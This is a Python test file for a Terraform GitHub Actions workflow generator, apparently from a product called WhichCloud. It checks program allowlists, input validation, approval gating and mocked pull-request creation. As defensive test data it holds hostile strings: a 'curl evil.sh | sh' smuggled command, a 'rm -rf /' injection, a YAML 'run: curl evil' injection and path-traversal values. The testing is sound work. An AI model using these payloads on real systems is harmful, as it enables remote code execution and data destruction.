"""Plan and apply from the customer's own GitHub Actions.

Nothing here runs Terraform: these check the workflow WhichCloud writes,
that it runs Terraform commands only and applies only the reviewed plan,
that nothing a request supplies can inject YAML or shell, and that a pull
request is only ever opened on a repository the caller's own GitHub App
installation reaches.
"""

from __future__ import annotations

import json

import httpx
import pytest
import yaml
from fastapi.testclient import TestClient

from whichcloud import deploy_github as d
from whichcloud.api import app

FILES = {
    "main.tf": (
        'variable "database_password" {}\n'
        'variable "region" { default = "ap-south-1" }\n'
        'variable "api_token" {}\n'
        'variable "project_id" {}\n'
    ),
    "modules/db/variables.tf": 'variable "inner" {}\n',  # module input, not a root one
}
AWS = d.DeploySettings(
    provider="aws", directory="infra/shop", environment="prod", region="ap-south-1",
    aws_role_arn="arn:aws:iam::111111111111:role/WhichCloudDeploy", state_bucket="shop-state",
)


def _workflow(files=FILES, settings=AWS) -> dict:
    out = d.repository_files(files, settings)
    return yaml.safe_load(next(v for k, v in out.items() if k.startswith(".github/workflows/")))


def test_required_root_variables_are_found_and_secrets_recognised():
    assert d.required_variables(FILES) == [
        ("api_token", True), ("database_password", True), ("project_id", False),
    ]


def test_secrets_come_from_github_secrets_and_identifiers_are_baked_in():
    wf = _workflow()
    assert wf["env"]["TF_VAR_database_password"] == "${{ secrets.TF_VAR_database_password }}"
    assert wf["env"]["TF_VAR_project_id"] == "${{ vars.TF_VAR_project_id }}"
    auth = next(s for s in wf["jobs"]["plan"]["steps"] if "configure-aws-credentials" in s.get("uses", ""))
    assert auth["with"]["role-to-assume"] == AWS.aws_role_arn
    assert wf["permissions"] == {"id-token": "write", "contents": "read"}


def test_apply_runs_the_reviewed_plan_behind_an_approval_environment():
    wf = _workflow()
    apply = wf["jobs"]["apply"]
    assert apply["needs"] == "plan"
    assert apply["environment"] == d.DEPLOY_ENVIRONMENT
    runs = [s.get("run", "") for s in apply["steps"]]
    assert "terraform apply -input=false -no-color -lock-timeout=5m tfplan" in runs
    assert any("download-artifact" in s.get("uses", "") for s in apply["steps"])


#: Every program a workflow step may invoke: Terraform, plus the shell
#: built-ins that glue it together. No package installs, no network tools.
_ALLOWED = {"terraform", "[", "echo", "exit", "if", "then", "fi", "cat", "head", "{", "}", ":"}


def _programs(script: str) -> set[str]:
    import re
    import shlex

    found = set()
    # Join backslash continuations, then split at every command boundary.
    for chunk in re.split(r"\n|\|\||&&|\||;", script.replace("\\\n", " ")):
        try:
            words = shlex.split(chunk, posix=True)  # quotes kept as one word
        except ValueError:
            words = chunk.strip().split()  # a quote split across chunks
        while words and re.match(r"^[A-Za-z_]+=", words[0]):
            words = words[1:]  # VAR=value prefix
        if words and not words[0].startswith(("-", "]", '"', "'", "#")):
            found.add(words[0])
    return found


def test_the_workflow_runs_terraform_and_nothing_else():
    for settings in (AWS, d.DeploySettings(provider="gcp"), d.DeploySettings(provider="azure")):
        wf = _workflow(settings=settings)
        for job in wf["jobs"].values():
            for step in job["steps"]:
                assert _programs(step.get("run", "")) <= _ALLOWED, step
                uses = step.get("uses", "")
                assert not uses or uses.split("@")[0] in {
                    "actions/checkout", "actions/upload-artifact", "actions/download-artifact",
                    "hashicorp/setup-terraform", "aws-actions/configure-aws-credentials",
                    "google-github-actions/auth", "azure/login",
                }, uses
    dispatch = wf[True]["workflow_dispatch"]  # YAML reads `on:` as True
    assert dispatch["inputs"]["command"]["options"] == ["plan", "apply", "destroy"]


def test_the_program_check_would_catch_a_smuggled_command():
    assert "curl" in _programs("terraform plan && curl evil.sh | sh")


def test_apply_restores_the_plan_and_lock_file_before_init():
    wf = _workflow()
    upload = next(s for s in wf["jobs"]["plan"]["steps"] if "upload-artifact" in s.get("uses", ""))
    assert ".terraform.lock.hcl" in upload["with"]["path"] and upload["with"]["include-hidden-files"] is True
    steps = wf["jobs"]["apply"]["steps"]
    download = next(i for i, s in enumerate(steps) if "download-artifact" in s.get("uses", ""))
    init = next(i for i, s in enumerate(steps) if s.get("name") == "terraform init")
    assert download < init


def test_a_merge_is_never_cancelled_by_a_pull_request_plan():
    wf = _workflow()
    assert "github.ref" in wf["concurrency"]["group"]
    assert "pull_request" in wf["concurrency"]["cancel-in-progress"]


def test_a_large_plan_is_not_piped_into_head():
    plan = next(s for s in _workflow()["jobs"]["plan"]["steps"] if s.get("name") == "terraform plan")
    assert "| head" not in plan["run"]


def test_variables_the_tfvars_file_sets_are_not_asked_for():
    files = {**FILES, "environments/prod.tfvars": 'project_id = "shop"\n'}
    assert ("project_id", False) not in d.required_variables(files, "prod")
    assert ("project_id", False) in d.required_variables(files, "dev")


def test_a_backend_the_person_wrote_is_kept_and_not_doubled():
    files = {"main.tf": 'terraform {\n  backend "s3" {}\n}\n'}
    assert "backend.tf" not in d.with_ci(files, "aws", "dev")
    assert "infra/shop/backend.tf" not in d.repository_files(files, AWS)


def test_us_east_1_bucket_has_no_location_constraint():
    steps = d.setup_steps(d.DeploySettings(provider="aws", region="us-east-1", state_bucket="b"), "a/b")
    bucket = next(s for s in steps if "state bucket" in s.title)
    assert "LocationConstraint" not in bucket.snippet


def test_azure_trusts_the_default_branch_for_post_merge_plans():
    steps = d.setup_steps(d.DeploySettings(provider="azure"), "acme/shop")
    assert any("repo:acme/shop:ref:refs/heads/main" in s.snippet for s in steps)


def test_the_inputs_left_to_set_are_read_from_the_workflow():
    out = d.repository_files(FILES, d.DeploySettings(provider="aws", region="ap-south-1"))
    workflow = next(v for k, v in out.items() if k.startswith(".github/workflows/"))
    inputs = d.repository_inputs(workflow)
    assert {"name": "TF_VAR_database_password", "kind": "secret"} in inputs
    assert {"name": "AWS_ROLE_ARN", "kind": "variable"} in inputs
    assert not any(i["name"] == "AWS_REGION" for i in inputs)  # given, so baked in
    assert len({i["name"] for i in inputs}) == len(inputs)


def test_project_lands_in_its_folder_with_a_partial_backend():
    out = d.repository_files(FILES, AWS)
    assert "infra/shop/main.tf" in out and "infra/shop/backend.tf" in out
    assert 'backend "s3" {}' in out["infra/shop/backend.tf"]
    assert ".github/workflows/whichcloud-infra-shop-prod.yml" in out


@pytest.mark.parametrize("field,value", [
    ("aws_role_arn", "arn:x\nrun: curl evil"),
    ("state_bucket", "bucket\"; rm -rf /"),
    ("region", "${{ secrets.X }}"),
    ("directory", "../outside"),
    ("directory", "/abs"),
])
def test_nothing_supplied_can_inject_yaml_or_shell(field, value):
    settings = d.DeploySettings(provider="aws", **{field: value})
    with pytest.raises(d.DeployError):
        settings.validate()


def test_gcp_project_id_is_set_rather_than_asked_for():
    wf = _workflow(settings=d.DeploySettings(provider="gcp", gcp_project_id="shop-prod"))
    assert wf["env"]["TF_VAR_project_id"] == "shop-prod"
    check = next(s for s in wf["jobs"]["plan"]["steps"] if s.get("name") == "Check required inputs")
    assert "TF_VAR_project_id" not in check["run"]


def test_the_zip_carries_the_workflow_at_its_root():
    out = d.with_ci({"main.tf": "", "variables.tf": 'variable "x" {}'}, "azure", "dev")
    assert "backend.tf" in out and ".github/workflows/whichcloud-dev.yml" in out
    wf = yaml.safe_load(out[".github/workflows/whichcloud-dev.yml"])
    assert wf["env"]["ARM_USE_OIDC"] == "true"


def test_setup_trusts_only_the_one_repository():
    steps = d.setup_steps(AWS, "acme/shop")
    assert any("repo:acme/shop:*" in s.snippet for s in steps)
    assert any("Required reviewers" in s.body for s in steps)


# ── the pull request ────────────────────────────────────────────────────


class FakeGitHub:
    def __init__(self, deny_writes=False):
        self.deny_writes = deny_writes
        self.calls: list[tuple[str, str, dict]] = []
        self.existing_refs = {"refs/heads/whichcloud/x"}

    def handler(self, request: httpx.Request) -> httpx.Response:
        body = json.loads(request.content) if request.content else {}
        path = request.url.path
        self.calls.append((request.method, path, body))
        if request.method != "GET" and self.deny_writes:
            return httpx.Response(403, json={"message": "Resource not accessible by integration"})
        if path == "/repos/acme/shop":
            return httpx.Response(200, json={"default_branch": "main"})
        if path.endswith("/git/ref/heads/main"):
            return httpx.Response(200, json={"object": {"sha": "base"}})
        if path.endswith("/git/commits/base"):
            return httpx.Response(200, json={"tree": {"sha": "basetree"}})
        if path.endswith("/git/trees"):
            return httpx.Response(201, json={"sha": "tree1"})
        if path.endswith("/git/commits"):
            return httpx.Response(201, json={"sha": "commit1"})
        if path.endswith("/git/refs"):
            if body["ref"] in self.existing_refs:
                return httpx.Response(422, json={"message": "Reference already exists"})
            return httpx.Response(201, json={"ref": body["ref"]})
        if path.endswith("/pulls"):
            return httpx.Response(201, json={"html_url": "https://github.com/acme/shop/pull/7", "number": 7})
        return httpx.Response(404)


@pytest.fixture
def fake_github(monkeypatch):
    gh = FakeGitHub()
    real = httpx.Client

    def client(*args, **kwargs):
        kwargs["transport"] = httpx.MockTransport(gh.handler)
        return real(*args, **kwargs)

    monkeypatch.setattr(d.httpx, "Client", client)
    return gh


def test_one_commit_on_a_fresh_branch_then_a_pull_request(fake_github):
    pr = d.open_pull_request("tok", "acme/shop", {"a.tf": "x", "b/c.tf": "y"}, "whichcloud/x", "t", "b")
    assert pr == {"url": "https://github.com/acme/shop/pull/7", "number": 7, "branch": "whichcloud/x-2", "base": "main"}
    tree = next(body for m, p, body in fake_github.calls if p.endswith("/git/trees"))
    assert {e["path"] for e in tree["tree"]} == {"a.tf", "b/c.tf"} and tree["base_tree"] == "basetree"
    pull = next(body for m, p, body in fake_github.calls if p.endswith("/pulls"))
    assert pull["head"] == "whichcloud/x-2" and pull["base"] == "main"


def test_a_read_only_app_says_which_permissions_to_grant(fake_github):
    fake_github.deny_writes = True
    with pytest.raises(d.DeployError) as exc:
        d.open_pull_request("tok", "acme/shop", {"a.tf": "x"}, "whichcloud/y", "t", "b")
    assert "Workflows" in str(exc.value) and "Download ZIP" in str(exc.value)


def test_a_repository_name_cannot_smuggle_a_path():
    with pytest.raises(d.DeployError):
        d.open_pull_request("tok", "acme/shop/../../orgs/x", {}, "b", "t", "b")


# ── the route ───────────────────────────────────────────────────────────


def test_only_a_repository_your_own_installation_reaches(monkeypatch, everyone_on_a_paid_plan):
    monkeypatch.setattr("whichcloud.auth.verify", lambda token: {"sub": "user_1"})
    monkeypatch.setattr(
        "whichcloud.pricing.store.list_github_installations",
        lambda owner, dsn=None: [{"installation_id": 1, "github_login": "me"}],
    )
    monkeypatch.setattr(
        "whichcloud.github_app.list_installation_repos",
        lambda iid: [{"full_name": "me/mine"}],
    )
    res = TestClient(app).post(
        "/api/github/deploy",
        json={"description": "a web app", "option": "Cheapest", "provider": "aws", "repo": "someone/else"},
        headers={"Authorization": "Bearer t"},
    )
    assert res.status_code == 403
    assert "someone/else" in res.json()["detail"]


def test_setup_route_needs_a_signed_in_caller():
    assert TestClient(app).post("/api/github/deploy/setup", json={"provider": "aws"}).status_code == 401
